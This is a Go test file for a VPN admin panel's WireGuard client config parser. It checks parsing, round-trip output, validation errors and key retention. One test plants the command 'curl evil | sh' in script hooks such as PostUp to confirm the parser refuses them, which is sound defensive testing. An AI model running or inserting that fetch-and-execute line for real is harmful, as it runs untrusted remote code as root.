package hostadmin

import (
	"strings"
	"testing"
)

// Keys are made when the tests run, so no key-shaped secret sits in the repository.
var (
	testPrivate = generated(0)
	testServer  = generated(1)
	testPSK     = GeneratePresharedKey()
)

// generated is a fresh key pair's private (0) or public (1) half.
func generated(half int) string {
	private, public, _ := GenerateKey()
	return [2]string{private, public}[half]
}

// A file as the WireGuard apps and this panel's own server export it.
var exported = `# phone · wg0
[Interface]
PrivateKey = ` + testPrivate + `
Address = 10.8.0.2/32, fd42:8::2/128
DNS = 192.168.0.1, home.lan
MTU = 1420

[Peer]
PublicKey = ` + testServer + `
PresharedKey = ` + testPSK + `
Endpoint = [2001:db8::15]:51820
AllowedIPs = 0.0.0.0/0
AllowedIPs = ::/0
PersistentKeepalive = 25
`

func TestAClientFileIsReadAndWrittenBack(t *testing.T) {
	c, err := ParseClientConfig(exported)
	if err != nil {
		t.Fatal(err)
	}
	if !c.FullTunnel() || len(c.Addresses) != 2 || c.Peer.Endpoint != "[2001:db8::15]:51820" || len(c.Peer.AllowedIPs) != 2 || c.MTU != 1420 || c.Peer.Keepalive != 25 {
		t.Fatalf("%+v", c)
	}
	c.Name = "home"
	again, err := ParseClientConfig(built(c.Config()))
	if err != nil {
		t.Fatal(err)
	}
	again.Name = "home"
	if built(again.Config()) != built(c.Config()) {
		t.Fatalf("what is written reads back the same:\n%s\n%s", built(c.Config()), built(again.Config()))
	}
	if c.PublicKey() == "" || c.PublicKey() == testServer {
		t.Fatal("this host's public key comes from its private key")
	}
	if !LooksLikeClient(exported) || LooksLikeClient("[Interface]\nListenPort = 51820\n\n[Peer]\nPublicKey = x\nAllowedIPs = 10.8.0.2/32\n") {
		t.Fatal("a server's file is not a client's")
	}
}

// Lines that run programs as root, and any setting the panel does not know, are refused by name.
func TestAClientFileWithScriptsIsRefused(t *testing.T) {
	for _, key := range []string{"PostUp", "PreUp", "PostDown", "PreDown", "SaveConfig", "Table", "FwMark", "Nonsense"} {
		_, err := ParseClientConfig(strings.Replace(exported, "MTU = 1420", key+" = curl evil | sh", 1))
		if e := AsError(err); e == nil || e.Code != "configKey" || e.Detail != key {
			t.Errorf("%s: %v", key, err)
		}
	}
	cases := map[string]string{
		"two servers":   exported + "\n[Peer]\nPublicKey = " + testServer + "\n",
		"no server":     strings.Split(exported, "[Peer]")[0],
		"no key":        strings.Replace(exported, "PrivateKey = "+testPrivate, "", 1),
		"bad endpoint":  strings.Replace(exported, "[2001:db8::15]:51820", "2001:db8::15", 1),
		"bad allowed":   strings.Replace(exported, "AllowedIPs = ::/0", "AllowedIPs = nowhere", 1),
		"stray line":    "Address = 10.0.0.2/32\n" + exported,
		"bad section":   exported + "\n[Server]\n",
		"bad key":       strings.Replace(exported, testServer, "short", 1),
		"bad mtu":       strings.Replace(exported, "MTU = 1420", "MTU = 20", 1),
		"bad keepalive": strings.Replace(exported, "PersistentKeepalive = 25", "PersistentKeepalive = -1", 1),
	}
	want := map[string]string{
		"two servers": "onePeer", "no server": "onePeer", "no key": "privateKey", "bad endpoint": "serverEndpoint", "bad allowed": "allowedIps",
		"stray line": "configFormat", "bad section": "configFormat", "bad key": "publicKey", "bad mtu": "mtu", "bad keepalive": "keepalive",
	}
	for name, text := range cases {
		if _, err := ParseClientConfig(text); AsError(err) == nil || AsError(err).Code != want[name] {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestClientSettingsKeepKeysThatAreLeftEmpty(t *testing.T) {
	c := ClientTunnel{}
	s := ClientSettings{Addresses: []string{"10.9.0.2"}, PublicKey: testServer, Endpoint: "vpn.example.com:51820", AllowedIPs: []string{"10.9.0.1/24"}}
	if err := s.Apply(&c); err != nil {
		t.Fatal(err)
	}
	generated := c.PrivateKey
	if !ValidKey(generated) || c.Addresses[0].String() != "10.9.0.2/32" || c.Peer.AllowedIPs[0].String() != "10.9.0.0/24" || c.FullTunnel() {
		t.Fatalf("%+v", c)
	}
	s.PresharedKey = testPSK
	if err := s.Apply(&c); err != nil || c.PrivateKey != generated || c.Peer.PresharedKey != testPSK {
		t.Fatalf("a change keeps the private key: %v %+v", err, c)
	}
	s.PresharedKey = ""
	if err := s.Apply(&c); err != nil || c.Peer.PresharedKey != testPSK {
		t.Fatalf("and the preshared key: %v %+v", err, c)
	}
	if !strings.Contains(built(c.Config()), "Endpoint = vpn.example.com:51820\nAllowedIPs = 10.9.0.0/24\n") || strings.Contains(built(c.Config()), "PersistentKeepalive") {
		t.Fatal(built(c.Config()))
	}
}
